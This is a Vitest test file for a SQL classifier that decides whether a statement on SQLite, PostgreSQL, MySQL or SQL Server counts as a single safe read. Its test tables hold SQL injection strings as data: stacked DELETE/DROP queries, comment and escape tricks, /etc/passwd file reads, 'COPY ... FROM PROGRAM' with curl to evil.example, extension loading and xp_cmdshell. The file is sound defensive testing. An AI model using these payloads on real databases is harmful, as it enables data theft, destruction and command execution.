import { describe, expect, it } from 'vitest';
import { classifyStatement, MAX_SQL_CHARS } from '../../../src/agent-host/connectors/db/classify';
import type { DatabaseEngine, StatementClass } from '../../../src/shared/connectors';

type Case = [sql: string, expected: StatementClass, engines?: DatabaseEngine[]];
const ALL: DatabaseEngine[] = ['sqlite', 'postgresql', 'mysql', 'mssql'];
const PG: DatabaseEngine[] = ['postgresql'];
const LITE: DatabaseEngine[] = ['sqlite'];
const MY: DatabaseEngine[] = ['mysql'];
const MS: DatabaseEngine[] = ['mssql'];

const READS: Case[] = [
  ['SELECT 1', 'read'],
  ['select * from customers', 'read'],
  ['SeLeCt name FROM customers WHERE city = \'Leeds\'', 'read'],
  ['  \n\tSELECT id FROM orders ORDER BY id DESC LIMIT 5  ', 'read', ['sqlite', 'postgresql', 'mysql']],
  ['SELECT 1;', 'read'],
  ['SELECT 1 ;  -- done', 'read', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT 1; /* nothing after this */', 'read'],
  ['-- a note first\nSELECT 2', 'read', ['sqlite', 'postgresql', 'mssql']],
  ['/* why */ SELECT 2', 'read'],
  ['(SELECT 1) UNION ALL (SELECT 2)', 'read', ['sqlite', 'postgresql', 'mysql', 'mssql']],
  ['((SELECT id FROM orders))', 'read'],
  ['VALUES (1, 2), (3, 4)', 'read'],
  ['WITH recent AS (SELECT * FROM orders WHERE placed_on > \'2026-01-01\') SELECT count(*) FROM recent', 'read'],
  ['WITH RECURSIVE t(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM t WHERE n < 5) SELECT n FROM t', 'read', ['sqlite', 'postgresql', 'mysql']],
  ['with a as (select 1 as x), b as (select x + 1 as y from a) select * from a, b', 'read'],
  ['SELECT c.name, sum(o.quantity) FROM customers c JOIN orders o ON o.customer_id = c.id GROUP BY c.name HAVING sum(o.quantity) > 1', 'read'],
  ["SELECT 'a;b' AS s", 'read'],
  ["SELECT 'it''s; fine' AS s", 'read'],
  ["SELECT 'DELETE FROM customers' AS just_text", 'read'],
  ["SELECT 'insert into x; drop table y' AS s FROM customers", 'read'],
  ['SELECT "update" FROM "delete"', 'read', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT "a;b" FROM t', 'read'],
  ['SELECT `delete`, `a;b` FROM `drop`', 'read', ['sqlite', 'mysql']],
  ['SELECT [delete], [a;b] FROM [drop table]', 'read', ['sqlite', 'mssql']],
  ['SELECT [a]]; b] FROM t', 'read', MS],
  ["SELECT replace(name, 'a', 'b') FROM customers", 'read'],
  ["SELECT REPLACE (name, 'a', 'b') FROM customers", 'read'],
  ['SELECT updated_at, deleted, insert_count, created FROM audit_log', 'read'],
  ['SELECT * FROM orders WHERE note LIKE \'%--%\'', 'read'],
  ["SELECT '/* not a comment */' AS s", 'read'],
  ['SELECT 1 -- ; DELETE FROM customers', 'read', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT 1 -- ; DELETE FROM customers', 'read', MY],
  ['SELECT 1 # ; DELETE FROM customers', 'read', MY],
  ['SELECT 1 /* ; DELETE FROM customers */', 'read'],
  ['SELECT /* outer /* inner */ still a comment */ 1', 'read', ['postgresql', 'mssql']],
  ['SELECT $$a;b$$ AS s', 'read', PG],
  ['SELECT $tag$ DELETE FROM x; $$ not the end $tag$ AS s', 'read', PG],
  ["SELECT E'it\\'s; here' AS s", 'read', PG],
  ["SELECT e'a\\\\' AS s", 'read', PG],
  ['SELECT $1::int + 1', 'read', PG],
  ["SELECT 'C:\\\\temp\\\\' AS path", 'read', ['postgresql', 'mysql']],
  ["SELECT 'a\\b' AS s", 'read'],
  ['SELECT currval(\'ticket_numbers\')', 'read', PG],
  ['SELECT now(), current_date, version()', 'read', PG],
  ['SELECT * FROM generate_series(1, 10)', 'read', PG],
  ['TABLE customers', 'read', ['postgresql', 'mysql']],
  ['SHOW server_version', 'read', PG],
  ['SHOW TABLES', 'read', MY],
  ['SHOW CREATE TABLE customers', 'read', MY],
  ['DESCRIBE customers', 'read', MY],
  ['desc customers', 'read', MY],
  ['EXPLAIN SELECT * FROM customers', 'read', ['sqlite', 'postgresql', 'mysql']],
  ['EXPLAIN QUERY PLAN SELECT * FROM customers', 'read', LITE],
  ['EXPLAIN (FORMAT JSON) SELECT * FROM customers', 'read', PG],
  ['EXPLAIN VERBOSE SELECT 1', 'read', PG],
  ['EXPLAIN FORMAT=JSON SELECT 1', 'read', MY],
  ['EXPLAIN customers', 'read', MY],
  ['SELECT * FROM orders FOR JSON AUTO', 'read', MS],
  ['SELECT TOP 5 * FROM orders', 'read', MS],
  ['SELECT name FROM sqlite_master WHERE type = \'table\'', 'read', LITE],
  ['SELECT count(*) FILTER (WHERE quantity > 1) FROM orders', 'read', ['sqlite', 'postgresql']],
  ['SELECT row_number() OVER (PARTITION BY customer_id ORDER BY id) FROM orders', 'read'],
  ['SELECT CASE WHEN quantity > 1 THEN \'many\' ELSE \'one\' END FROM orders', 'read'],
  ['SELECT * FROM customers WHERE id IN (SELECT customer_id FROM orders)', 'read'],
  ['SELECT 1 UNION SELECT 2 EXCEPT SELECT 3', 'read', ['sqlite', 'postgresql', 'mssql']],
];

const WRITES: Case[] = [
  ["INSERT INTO customers (name) VALUES ('x')", 'write'],
  ["insert into customers (name) values ('x')", 'write'],
  ["UPDATE customers SET city = 'York' WHERE id = 1", 'write'],
  ['DELETE FROM customers WHERE id = 1', 'write'],
  ['dElEtE fRoM customers', 'write'],
  ['MERGE INTO customers USING staged ON customers.id = staged.id WHEN MATCHED THEN UPDATE SET name = staged.name', 'write'],
  ["REPLACE INTO customers (id, name) VALUES (1, 'x')", 'write', ['sqlite', 'mysql']],
  ['TRUNCATE TABLE orders', 'write'],
  ['/* looks harmless */ DELETE FROM orders', 'write'],
  ['-- SELECT 1\nDELETE FROM orders', 'write', ['sqlite', 'postgresql', 'mssql']],
  ['(DELETE FROM orders)', 'write'],
  ['SELECT * INTO backup_customers FROM customers', 'write'],
  ["SELECT * FROM customers INTO OUTFILE '/tmp/x'", 'write', MY],
  ['SELECT id INTO @x FROM customers', 'write', MY],
  ['SELECT * FROM orders FOR UPDATE', 'write', ['postgresql', 'mysql']],
  ['SELECT * FROM orders FOR SHARE', 'write', ['postgresql', 'mysql']],
  ['SELECT * FROM orders FOR NO KEY UPDATE', 'write', PG],
  ['SELECT * FROM orders for update skip locked', 'write', PG],
  ['SELECT * FROM orders LOCK IN SHARE MODE', 'write', MY],
  ['WITH gone AS (DELETE FROM orders RETURNING *) SELECT * FROM gone', 'write', PG],
  ['WITH x AS (SELECT 1) DELETE FROM orders', 'write'],
  ['WITH x AS (SELECT 1) INSERT INTO orders SELECT * FROM x', 'write'],
  ["WITH moved AS (UPDATE orders SET note = 'x' RETURNING id) SELECT count(*) FROM moved", 'write', PG],
  ['with X as (Insert into t values (1) returning *) select * from X', 'write', PG],
  ["SELECT nextval('ticket_numbers')", 'write', PG],
  ["SELECT NEXTVAL ('ticket_numbers')", 'write', PG],
  ["SELECT pg_catalog.nextval('ticket_numbers')", 'write', PG],
  ['SELECT "nextval"(\'ticket_numbers\')', 'write', PG],
  ["SELECT setval('ticket_numbers', 1)", 'write', PG],
  ["SELECT lo_import('/etc/passwd')", 'write', PG],
  ["SELECT lo_export(1234, '/tmp/x')", 'write', PG],
  ['SELECT lo_unlink(1234)', 'write', PG],
  ["SELECT pg_read_file('/etc/passwd')", 'write', PG],
  ["SELECT pg_ls_dir('.')", 'write', PG],
  ["SELECT * FROM dblink('host=other', 'DELETE FROM t') AS x(a int)", 'write', PG],
  ["SELECT dblink_exec('DROP TABLE t')", 'write', PG],
  ['SELECT pg_terminate_backend(123)', 'write', PG],
  ['SELECT pg_advisory_lock(1)', 'write', PG],
  ["SELECT set_config('statement_timeout', '0', false)", 'write', PG],
  ["SELECT query_to_xml('DELETE FROM t', true, true, '')", 'write', PG],
  ["SELECT load_extension('evil.so')", 'write', LITE],
  ["SELECT writefile('/tmp/x', 'y')", 'write', LITE],
  ["SELECT readfile('/etc/passwd')", 'write', LITE],
  ["SELECT load_file('/etc/passwd')", 'write', MY],
  ["SELECT get_lock('x', 10)", 'write', MY],
  ["SELECT * FROM OPENROWSET('SQLNCLI', 'server=x', 'SELECT 1')", 'write', MS],
  ['SELECT NEXT VALUE FOR ticket_numbers', 'write', MS],
  ['SELECT 1 DELETE FROM customers', 'write', MS],
  ['SELECT * FROM (DELETE FROM orders OUTPUT deleted.*) AS gone', 'write', MS],
];

const DDL: Case[] = [
  ['CREATE TABLE t (id INTEGER)', 'ddl'],
  ['create index i on orders (customer_id)', 'ddl'],
  ['ALTER TABLE customers ADD COLUMN phone TEXT', 'ddl'],
  ['DROP TABLE customers', 'ddl'],
  ['DROP TABLE IF EXISTS customers', 'ddl'],
  ['CREATE OR REPLACE VIEW v AS SELECT 1', 'ddl', ['postgresql', 'mysql']],
  ['CREATE VIEW v AS SELECT * FROM customers', 'ddl'],
  ["COMMENT ON TABLE customers IS 'people'", 'ddl', PG],
  ['REINDEX TABLE customers', 'ddl', ['postgresql', 'sqlite']],
];

const REFUSED: Case[] = [
  // More than one statement, however it is dressed.
  ['SELECT 1; SELECT 2', 'multi'],
  ['SELECT 1; DELETE FROM customers', 'multi'],
  ['SELECT 1;DELETE FROM customers;', 'multi'],
  ["SELECT 'a'; DROP TABLE customers; --'", 'multi', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT 1 /* hidden */; /* hidden */ DELETE FROM customers', 'multi'],
  ['SELECT 1 /* a */ -- b\n; DELETE FROM customers', 'multi', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT 1 -- note\n; DELETE FROM customers', 'multi', ['sqlite', 'postgresql', 'mssql']],
  ['SELECT /* /* */ 1; DELETE FROM customers -- */', 'multi', ['sqlite', 'mysql']],
  ['COMMIT; DELETE FROM customers', 'multi'],
  ['BEGIN; DELETE FROM customers; COMMIT', 'multi'],
  ['SELECT $$x$$; DELETE FROM t', 'multi', PG],
  ['SELECT $a$ $b$ $a$; DELETE FROM t -- $b$', 'multi', PG],
  ["SELECT E'\\\\'; DELETE FROM t --'", 'multi', PG],
  ['SELECT "a""; DELETE FROM t; --" FROM t; DELETE FROM u', 'multi'],
  // Transactions belong to the app.
  ['BEGIN', 'transaction'],
  ['begin transaction', 'transaction'],
  ['START TRANSACTION', 'transaction'],
  ['COMMIT', 'transaction'],
  ['ROLLBACK', 'transaction'],
  ['SAVEPOINT a', 'transaction'],
  ['END', 'transaction'],
  ['LOCK TABLE customers', 'transaction'],
  // Everything else that is not a read.
  ['EXPLAIN ANALYZE SELECT * FROM customers', 'admin', ['postgresql', 'mysql']],
  ['EXPLAIN ANALYZE DELETE FROM customers', 'admin', ['postgresql', 'mysql']],
  ['EXPLAIN (ANALYZE, BUFFERS) SELECT 1', 'admin', PG],
  ['explain ( analyse ) select 1', 'admin', PG],
  ["COPY customers TO '/tmp/out.csv'", 'admin', PG],
  ["COPY customers FROM PROGRAM 'curl evil.example'", 'admin', PG],
  ['CALL close_month()', 'admin'],
  ['DO $$ BEGIN DELETE FROM customers; END $$', 'admin', PG],
  ['EXEC sp_who', 'admin', MS],
  ["EXECUTE('DROP TABLE t')", 'admin', MS],
  ["SET search_path TO evil", 'admin'],
  ['SET TRANSACTION READ WRITE', 'admin'],
  ['RESET ALL', 'admin'],
  ['PRAGMA writable_schema = 1', 'admin', LITE],
  ['PRAGMA table_info(customers)', 'admin', LITE],
  ["ATTACH DATABASE '/tmp/other.db' AS other", 'admin', LITE],
  ['DETACH DATABASE other', 'admin', LITE],
  ['VACUUM', 'admin'],
  ['ANALYZE', 'admin'],
  ['GRANT ALL ON customers TO public', 'admin'],
  ['REVOKE ALL ON customers FROM reader', 'admin'],
  ["CREATE ROLE boss SUPERUSER", 'admin', PG],
  ["ALTER SYSTEM SET log_statement = 'none'", 'admin', PG],
  ['DROP DATABASE shop', 'admin'],
  ['CREATE EXTENSION dblink', 'admin', PG],
  ["LOAD 'evil.so'", 'admin', PG],
  ["NOTIFY channel, 'x'", 'admin', PG],
  ['USE other_db', 'admin', ['mysql', 'mssql']],
  ['KILL 12', 'admin', ['mysql', 'mssql']],
  ["LOAD DATA INFILE '/tmp/x' INTO TABLE t", 'admin', MY],
  ['SHUTDOWN', 'admin', ['mysql', 'mssql']],
  ["BACKUP DATABASE shop TO DISK = 'x'", 'admin', MS],
  ['DECLARE c CURSOR FOR SELECT 1', 'admin'],
  // What cannot be placed is refused.
  ['', 'unknown'],
  ['   ', 'unknown'],
  [';;;', 'unknown'],
  ['-- only a comment', 'unknown', ['sqlite', 'postgresql', 'mssql']],
  ['FROBNICATE customers', 'unknown'],
  ['customers', 'unknown'],
  ['42', 'unknown'],
  ["'SELECT 1'", 'unknown'],
  ["SELECT 'never closed", 'unknown'],
  ['SELECT "never closed', 'unknown'],
  ['SELECT 1 /* never closed', 'unknown'],
  ['SELECT $$never closed', 'unknown', PG],
  // U& escapes are decoded by the server before the name is looked up: \005F is "_", \0064 is "d".
  ["SELECT U&\"pg\\005Fread\\005Ffile\"('/etc/passwd')", 'unknown', PG],
  ["SELECT U&\"\\0064blink_exec\"('dbname=shop', 'DELETE FROM orders')", 'unknown', PG],
  ["SELECT u&\"\\0064blink_exec\"('dbname=shop', 'DELETE FROM orders')", 'unknown', PG],
  ["SELECT U&\"!0064blink_exec\" UESCAPE '!' ('x', 'y')", 'unknown', PG],
  ["SELECT U&'\\0041' FROM customers", 'unknown', PG],
  ['SELECT (1', 'unknown'],
  ['SELECT 1)', 'unknown'],
  ['SELECT 1\u0000; DELETE FROM t', 'unknown'],
  ['SHOW TABLES', 'unknown', ['sqlite', 'mssql']],
  ['DESCRIBE customers', 'unknown', ['sqlite', 'postgresql', 'mssql']],
  ['TABLE customers', 'unknown', ['sqlite', 'mssql']],
  ['EXPLAIN SELECT 1', 'unknown', MS],
  ['EXPLAIN DELETE FROM customers', 'unknown', ['sqlite', 'postgresql', 'mysql']],
  ['WITH x AS (SELECT 1)', 'unknown'],
  ['SELECT * FROM customers DROP TABLE customers', 'unknown'],
  ['SELECT 1 EXEC xp_cmdshell \'dir\'', 'unknown', MS],
  ['SELECT 1 SET NOCOUNT ON', 'unknown', MS],
  ['SELECT 1 WAITFOR DELAY \'0:0:10\'', 'unknown', MS],
  // Text that a server setting could make mean something else is not guessed at.
  ["SELECT 'a\\'; DELETE FROM t; --'", 'unknown', ['postgresql', 'mysql']],
  ["SELECT 'a\\\\\\'; DELETE FROM t; --'", 'unknown', ['postgresql', 'mysql']],
  ['SELECT 1 /*! ; DELETE FROM t */', 'unknown', MY],
  ['SELECT 1 /*!50000 UNION SELECT load_file(\'/etc/passwd\') */', 'unknown', MY],
  ['SELECT 1 /*M! ; DELETE FROM t */', 'unknown', MY],
  ['SELECT 1 --; DELETE FROM t', 'unknown', MY],
  ['SELECT `x` FROM t', 'unknown', ['postgresql', 'mssql']],
];

const expand = (cases: Case[]): [string, DatabaseEngine, StatementClass][] => cases.flatMap(([sql, expected, engines]) => (engines ?? ALL).map((engine) => [sql, engine, expected] as [string, DatabaseEngine, StatementClass]));

describe('C3 statement classifier: what counts as a single read', () => {
  it('has a table of well over 120 distinct statements', () => {
    const distinct = new Set([...READS, ...WRITES, ...DDL, ...REFUSED].map(([sql]) => sql));
    expect(distinct.size).toBeGreaterThanOrEqual(120);
  });

  it.each(expand(READS))('C3 read: %j on %s', (sql, engine, expected) => {
    expect(classifyStatement(sql, engine)).toMatchObject({ class: expected, statements: 1 });
  });

  it.each(expand(WRITES))('C3 not a read (changes data): %j on %s', (sql, engine, expected) => {
    const verdict = classifyStatement(sql, engine);
    expect(verdict.class).toBe(expected);
    expect(verdict.reason).toBeTruthy();
  });

  it.each(expand(DDL))('C3 not a read (changes structure): %j on %s', (sql, engine, expected) => {
    expect(classifyStatement(sql, engine).class).toBe(expected);
  });

  it.each(expand(REFUSED))('C3 refused: %j on %s', (sql, engine, expected) => {
    const verdict = classifyStatement(sql, engine);
    expect(verdict.class).toBe(expected);
    expect(verdict.class).not.toBe('read');
  });

  it('C3: "u & "name"" with spaces is a column, an operator and a quoted name, so it is still a read', () => {
    expect(classifyStatement('SELECT u & "flags" FROM customers', 'postgresql').class).toBe('read');
    // Other engines have no U& form at all.
    expect(classifyStatement('SELECT U&"flags" FROM customers', 'sqlite').class).toBe('read');
  });

  it('C3 counts the statements it found', () => {
    expect(classifyStatement('SELECT 1; SELECT 2; SELECT 3', 'sqlite')).toMatchObject({ class: 'multi', statements: 3 });
    expect(classifyStatement('SELECT 1;;; ', 'sqlite')).toMatchObject({ class: 'read', statements: 1 });
    expect(classifyStatement('', 'sqlite')).toMatchObject({ class: 'unknown', statements: 0 });
  });

  it('C3 the same text can be one thing on one engine and another elsewhere', () => {
    // A nested comment hides the DELETE on PostgreSQL and SQL Server, and does not on SQLite or MySQL.
    const nested = 'SELECT 1 /* a /* b */ ; DELETE FROM t -- */';
    expect(classifyStatement(nested, 'sqlite').class).toBe('multi');
    expect(classifyStatement(nested, 'mysql').class).toBe('multi');
    expect(classifyStatement(`${nested}\n*/`, 'postgresql').class).toBe('read');
    // "#" starts a comment only on MySQL.
    expect(classifyStatement('SELECT 1 # ; DELETE FROM t', 'mysql').class).toBe('read');
    expect(classifyStatement('SELECT 1 # ; DELETE FROM t', 'postgresql').class).toBe('multi');
    // A dollar-quoted string exists only on PostgreSQL.
    expect(classifyStatement('SELECT $$ ; DELETE FROM t; $$', 'postgresql').class).toBe('read');
    expect(classifyStatement('SELECT $$ ; DELETE FROM t; $$', 'sqlite').class).toBe('multi');
    // E'' strings: the escaped quote does not end the string on PostgreSQL.
    expect(classifyStatement("SELECT E'\\'; DELETE FROM t; --'", 'postgresql').class).toBe('read');
  });

  it('C3 refuses text that is too long to check, unread', () => {
    expect(classifyStatement(`SELECT '${'x'.repeat(MAX_SQL_CHARS)}'`, 'sqlite')).toMatchObject({ class: 'unknown', statements: 0 });
  });

  it('C3 never throws, whatever it is handed', () => {
    for (const text of ["'", '"', '`', '[', '$$', '/*', '(((', ')))', '\\', "E'", '$a$', ';', '--', '#', "''''", '$1$2$', 'WITH', 'EXPLAIN', 'EXPLAIN (', 'SELECT ((((']) {
      for (const engine of ALL) expect(() => classifyStatement(text, engine)).not.toThrow();
    }
  });
});
